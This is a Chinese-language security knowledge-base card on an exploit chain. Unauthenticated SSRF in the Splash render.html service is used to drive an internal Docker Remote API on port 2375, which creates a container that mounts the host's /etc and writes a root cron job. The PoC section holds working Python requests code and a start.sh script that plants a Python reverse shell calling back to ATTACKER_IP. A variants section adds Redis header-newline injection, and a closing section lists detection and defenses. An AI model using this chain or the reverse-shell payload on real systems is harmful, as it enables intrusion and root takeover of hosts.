---
id: web-generic-ssrf-splash-render-html-post-docker-api-etc-crontab-root
title: Splash 渲染服务 render.html 未鉴权带回显 SSRF：POST 透传内网 Docker Remote API 2375，创建挂载宿主 /etc 的容器写 crontab 获取 root
type: scenario
domain: web
path: web/generic/ssrf
technique: splash-render-html-post-ssrf-docker-api-etc-crontab-root
tags:
- ssrf
- splash
- headless-browser
- render-service
- post-request
- docker
- docker-api
- tcp-2375
- container-escape
- crontab
- internal-network
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1513
  verified_at: '2026-12-22T07:37:01+08:00'
  notes: 已对照原文核对：Splash render.html 未鉴权带回显 SSRF、http_method/headers/body 透传 POST 打内网 Docker Remote API 2375、挂载宿主 /etc 写 crontab 反弹获取 root 的机制与原文脚本一致；Lua 沙箱、gopher、Redis header 换行注入项按原文标注为不可利用或未完成实证；原文外链图片未下载，卡片未依赖图中独有细节；原文版本仅为测试环境，未设 affected_versions。
url: /docs/web/generic/ssrf/web-generic-ssrf-splash-render-html-post-docker-api-etc-crontab-root/
draft: false
kb_aliases:
- Splash SSRF
- render.html SSRF
- Splash 未授权访问
- 渲染服务带回显 SSRF
- POST 透传 SSRF 打 Docker API
- http_method POST SSRF
- Splash 打内网 Docker Remote API
- 无头浏览器服务 SSRF
---

## 一句话结论

对外暴露的开源渲染服务 Splash（无鉴权、默认 8050 端口）允许任何人提交任意 URL 渲染并回显页面源码、截图与请求信息，构成带回显 SSRF；其 API 还能用 `http_method`/`headers`/`body` 参数把 POST 请求透传给内网目标，因此可直接调用内网未授权的 Docker Remote API（2375）：拉取攻击者构造的镜像 → 创建绑定了宿主机 `/etc` 目录的容器 → 容器启动脚本向宿主机 `/etc/crontab` 追加 root 反弹定时任务，最终拿到宿主机 root 权限。

## 原理

- **入口**：Splash 是 Python3/Twisted/QT5 实现、带 HTTP API 的无头浏览器渲染服务（默认 8050 HTTP、5023 telnet）。用户提交 url 后，服务用浏览器加载页面并把页面源码、截图、请求信息返回给前端，url 未做白名单/内网校验 → 服务端代发请求且响应回显 = 带回显 SSRF；官方文档未见认证机制，默认部署即公开可用。
- **为什么能打 POST 接口**：普通 SSRF 多只能 GET，而 Splash 的 `render.html` 等接口支持 `http_method` 参数（可指定 POST）以及 `headers`、`body` 参数，可向只能经 POST 调用的内网 HTTP API 发送带自定义 JSON body 的请求——本例即 Docker Remote API 的 `POST /images/create`、`POST /containers/create`、`POST /containers/{id}/start`。
- **Splash 的 API 用法坑**：向 `render.html` 提交目标 POST 请求时，目标 url 与 `http_method=POST` 放在 Splash 请求的 query 参数里，而目标请求的 `headers`（须为 JSON 对象）与 `body` 必须放在对 Splash 请求本身的 JSON body 中；用 GET 调 `render.html` 并把 `headers` 放 query 参数会得到 `400 BadOption`（`'headers' must be either a JSON array of (name, value) pairs or a JSON object`）。项目 issue 里记录了改用 POST + body 内传 headers 的用法。
- **为什么内网 Docker API 可被冒用**：旧版本/旧 Swarm 部署会让 dockerd 在 2375（明文）或 2376 上暴露且无认证；此时任何能访问该端口的进程都等价于宿主机 Docker 控制者。本例攻击者直连不到内网 `172.16.10.74:2375`，但对外 Splash 主机（192.168.1.120）可访问它，SSRF 补上了最后一跳。
- **为什么写宿主 /etc/crontab 得到 root**：创建容器时在 `HostConfig.Binds` 里写 `["/etc:/hostdir"]`（配合 `Volumes` 声明），新容器即把宿主机 `/etc` 可写地挂进 `/hostdir`；容器以默认 root 运行，`Cmd: ["/bin/sh","/start.sh",host,port]` 启动的脚本向 `/hostdir/crontab` 追加 `* * * * * root python -c '...socket 反弹...'`。宿主机 cron 每分钟以 root 执行该行 → 攻击端收到宿主 root shell。原文注记"挂载根目录有时候会出错"，故只挂 `/etc`，效果等同。
- **镜像从哪来**：目标当时可访问公网，故先本地 `docker build` 一个 `busybox:latest` + `/start.sh` 的镜像并 push 到 Docker Hub，再由 Docker API `/images/create?fromImage=...&tag=...` 让目标自行拉取，攻击者无需在目标上落地任何文件。

## 触发条件

- Splash 以默认配置（无认证）暴露在攻击者可达位置（公网或办公网），8050 端口可访问。
- Splash 所在主机能访问内网目标（本例内网 Docker Remote API 2375 仅内网可达、攻击者不可直连，正好由 SSRF 代发）。
- 内网存在未授权 Docker Remote API（2375 明文且无 TLS/认证；旧 Swarm 会向节点开放 2375/2376）。
- 目标主机能出网到镜像仓库（或内网 registry 有可用镜像），能完成 `/images/create` 拉取。
- 宿主机运行 cron 并读取 `/etc/crontab`，作为宿主上的执行触发点。

## 利用步骤

1. **发现入口**：扫描发现对外开放的 8050 端口，首页即 Splash 渲染界面；在 URL 框提交 `http://<内网IP>:<port>` 点击 "Render me!"，返回页面截图、请求信息和页面源码，确认带回显 SSRF。
2. **内网探测**：改用文档中的 `GET /render.html?url=http://<内网IP>:<port>` 逐个渲染内网服务（本例此前已知某网段运行着 Docker Remote API），响应/截图即为回显。
3. **准备反弹镜像**：本机写 `Dockerfile`（`FROM busybox:latest`、`ADD ./start.sh /start.sh`）与 `start.sh`（向 `/hostdir/crontab` 追加 `* * * * * root python -c '...socket 反弹...'`，参数为反弹 IP/端口）；`docker build` 后 push 到自己可用的镜像仓库。
4. **经 Splash 拉镜像**：`GET <splash>/render.html?url=<docker>/images/create?fromImage=<repo>/<img>&tag=latest&http_method=POST&body=&timeout=60`。
5. **经 Splash 创建容器**：`POST <splash>/render.html?http_method=POST&url=<docker>/containers/create&timeout=60`，JSON body 为 `{"headers":{"Content-Type":"application/json"},"body":"<Docker JSON>"}`，Docker JSON 中给出 `Image`、`Volumes`/`HostConfig.Binds` 绑定 `/etc:/hostdir`、`Cmd` 调 `/start.sh`；从返回 JSON 取容器 `Id`。
6. **经 Splash 启动容器**：同法 `url=<docker>/containers/<id>/start`（POST + `Content-Type: application/json` 空 body）。
7. **验证与收尾**：`GET <splash>/render.html?url=<docker>/containers/<id>/json` 匹配 `"ExitCode":0` 确认启动脚本执行成功；攻击端监听反弹端口，等宿主机 cron 触发拿到 root shell。

## PoC

说明：以下为原文利用脚本的最小化整理，IP、仓库名用占位符。

Splash 侧关键调用（Python + requests）：

```python
import json, re, requests

SPLASH = "http://SPLASH_HOST:8050/render.html"
DOCKER = "http://INNER_DOCKER_IP:2375"

# 1) 让目标 Docker 拉取攻击者预先 push 的镜像
requests.get(SPLASH, params={
    "url": f"{DOCKER}/images/create?fromImage=ATTACKER_REPO/busybox&tag=latest",
    "http_method": "POST", "body": "", "timeout": 60})

# 2) 创建容器：宿主 /etc 绑定到容器 /hostdir，启动脚本向 /hostdir/crontab 追加反弹任务
body = {
    "Image": "ATTACKER_REPO/busybox:latest",
    "Volumes": {"/etc": {"bind": "/hostdir", "mode": "rw"}},
    "HostConfig": {"Binds": ["/etc:/hostdir"]},
    "Cmd": ["/bin/sh", "/start.sh", "ATTACKER_IP", 12345],
}
r = requests.post(SPLASH, params={"url": f"{DOCKER}/containers/create",
                                  "http_method": "POST", "timeout": 60},
                  json={"headers": {"Content-Type": "application/json"},
                        "body": json.dumps(body)})
cid = re.search(r'"Id":"(\w+)"', r.text).group(1)

# 3) 启动容器（cron 写入宿主机 /etc/crontab 后等待触发）
requests.post(SPLASH, params={"url": f"{DOCKER}/containers/{cid}/start",
                              "http_method": "POST", "timeout": 10},
              json={"headers": {"Content-Type": "application/json"}, "body": ""})
```

容器内 `/start.sh`（镜像构建时 ADD 进去）：

```sh
#!/bin/sh
echo "* * * * * root python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\"$1\", $2));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call([\"/bin/sh\",\"-i\"]);'" >> /hostdir/crontab
```

结果校验：

```python
requests.get(SPLASH, params={"url": f"{DOCKER}/containers/{cid}/json"},
             json={"headers": {"Accept": "application/json"}})
# 响应含 "ExitCode":0 即启动脚本成功；等 cron 下一分钟触发，监听端口收到宿主 root shell
```

## 变体与关联

- **Lua 脚本沙箱（原文验证不通）**：Splash 支持自定义 Lua 脚本，默认 sandbox 只开放 `string/table/math/os` 模块；尝试 `local os = require("os")` 返回 not found（`require` 不可用），无法用 `os.execute` 直接命令执行。
- **gopher 不可用**：Splash 基于 QtWebKit，默认不支持 `gopher` 协议，不能像 curl 类 SSRF 那样用 gopher 封装任意 TCP 报文打内网 Redis 等服务。
- **headers 换行注入 Redis 协议命令（原文未给出完整利用实证）**：Splash 的 `headers` 可控且允许 `\n`，可把一行 Redis 命令塞进请求头。原文以 GET 方式请求内网 Redis 3.2.8，headers 设为 `{'config set dir /root\n': ''}`，Redis 端 `config get dir` 变成 `/root`，证明该行进入了 Redis 协议解析；但 Redis 检测到 `Host:` 等跨协议特征后主动断开（`Possible SECURITY ATTACK detected ... Connection aborted`），POST body 在断开前未发出，原文注明无法继续利用，换目标/版本是否可行未验证。
- 关联：[[cloud-container-docker-socket-tcp-escape]]（Docker socket / TCP 2375 可直接控制时的通用逃逸；本卡场景是攻击者无法直连 2375，只能经 SSRF 用 HTTP 报文调用 Docker API）。
- 关联：[[cloud-container-host-dir-bind-mount-etc-crontab-escape]]（同样以改写宿主 `/etc/crontab` 收尾；该卡是容器已误挂宿主目录后从容器内逃逸，本卡是经 Docker API 主动创建挂载宿主 `/etc` 的新容器）。
- 关联：[[web-generic-ssrf-minio-webrpc-loginsts-docker-build-escape]]（同类"SSRF → 内网 Docker API 2375 → 容器逃逸"链，入口换为 MinIO webrpc 与 `/build?remote=`）。
- 关联：[[web-generic-ssrf-crawl4ai-stream-endpoint-unauth]]、[[web-generic-ssrf-puppeteer-screenshot-host-includes-empty-file-view-source-range]]、[[web-generic-ssrf-selenium-grid-gopher-jsonwire-session-screenshot-file-read]]（渲染/无头浏览器类服务的 SSRF 入口）。
- 边界：Splash 访问不到内网、Docker API 有 TLS/来源限制、目标不能拉取镜像、或宿主 cron 不运行时该链不成立；写 `/etc/crontab` 依赖 cron 读取该文件（也可换 `/etc/cron.d`、`authorized_keys` 等其它宿主可执行点）。

## 检测与防御

- Splash 本身无认证机制：不要暴露在公网/不可信网段；临时加 HTTP basic 认证，彻底修复需改代码加认证与 url 白名单（原文修复建议）。
- 限制 Splash 出站：只允许访问业务所需地址，禁止访问 Docker API、云元数据、Redis 等内网管理端口；对用户提交的 url 做 scheme/host/端口白名单。
- Docker Remote API 收敛：不要开放 2375；旧 Swarm 会向节点开放 2375/2376，需用 iptables 限制（client 节点端口只允许 manager 访问，manager 端口加白名单）；启用 2376 双向 TLS。
- 检测：Splash 访问日志出现 `http_method=POST` 且 url 指向内网 2375/管理服务；Docker API 出现非管理来源的 `POST /images/create`、`POST /containers/create`（`HostConfig.Binds` 含 `/`、`/etc`）与随后的 `start`；宿主机 `/etc/crontab` 出现含 python/socket 反弹一行的 root 定时任务、异常新容器（busybox + 自定义脚本）、容器发起的异常外联回连。
- 容器侧防御：Docker API 加鉴权/只监听本机或 TLS 端口；容器最小权限运行、避免挂载宿主敏感目录；宿主机 cron 文件纳入完整性监控。
